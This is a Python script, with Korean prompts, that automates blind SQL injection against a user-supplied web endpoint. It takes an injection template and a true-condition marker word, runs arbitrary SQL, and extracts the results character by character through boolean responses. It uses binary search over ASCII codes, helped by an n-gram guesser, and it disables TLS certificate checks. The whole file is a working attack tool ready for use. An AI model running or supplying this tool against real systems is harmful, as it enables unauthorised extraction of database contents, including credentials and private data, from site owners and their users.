import json
import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

TOP_K = 5
MIN_PROB = 0.05

try:
    with open("model.json", "r", encoding="utf-8") as f:
        MODEL = json.load(f)
except FileNotFoundError:
    MODEL = {}


def _pick_dist(prev_chars):
    tri, bi, uni = MODEL.get("3", {}), MODEL.get("2", {}), MODEL.get("1", {})
    if len(prev_chars) >= 2 and prev_chars[-2:] in tri:
        return tri[prev_chars[-2:]]
    if prev_chars and prev_chars[-1:] in bi:
        return bi[prev_chars[-1:]]
    return uni


def predict_codes(prev_chars):
    dist = _pick_dist(prev_chars or "")
    if not dist:
        return []

    codes = []
    for ch, prob in sorted(dist.items(), key=lambda kv: kv[1], reverse=True):
        if prob < MIN_PROB:
            break
        if len(ch) == 1 and 33 <= ord(ch) <= 126:
            codes.append(ord(ch))
        if len(codes) >= TOP_K:
            break
    return codes


URL = input("URL: ")
method = int(input("GET[0], POST[1]: "))
include = int(input("미포함[0], 포함[1]: "))
cookie = {'PHPSESSID': 'YOUR_SESSION_ID'}

session = requests.Session()
session.cookies.update(cookie)

key = "data" if method else "params"
keyvalue = input(key + " 값: ")
format = input("공격 포맷: ")
word = input("참조건에 포함/미포함 되는 단어: ")


def send(fmt):
    param = {keyvalue: fmt}
    if method:
        res = session.post(URL, data=param, verify=False)
    else:
        res = session.get(URL, params=param, verify=False)
    return word in res.text


def find_char(substr_format, prev_char):
    if include ^ send(substr_format):
        return None

    for code in predict_codes(prev_char):
        if (not include) ^ send(substr_format.replace(">0", "=" + str(code))):
            return chr(code)

    lo, hi = 33, 126
    while True:
        half = (lo + hi) // 2
        if (not include) ^ send(substr_format.replace(">0", "=" + str(half))):
            return chr(half)
        elif (not include) ^ send(substr_format.replace(">0", ">" + str(half))):
            lo = half + 1
        else:
            hi = half - 1


def extract_field(base_format):
    extracted = ""
    for idx in range(1, 50 + 1):
        substr_format = base_format.replace("), 1", "), " + str(idx))
        prev = extracted[-2:]
        ch = find_char(substr_format, prev)
        if ch is None:
            break
        print(ch, end="", flush=True)
        extracted += ch
    print("")
    return extracted


while True:
    SQL = input("실행할 SQL문: ")
    new_format = format.replace("SQL", SQL)
    print("[Searching...]")

    if "limit" in SQL:
        for limit_idx in range(0, 50 + 1):
            limit_format = new_format.replace("t 0", "t " + str(limit_idx))
            if include ^ send(limit_format):
                break
            extract_field(limit_format)
        print("")
    else:
        extract_field(new_format)
        print("")
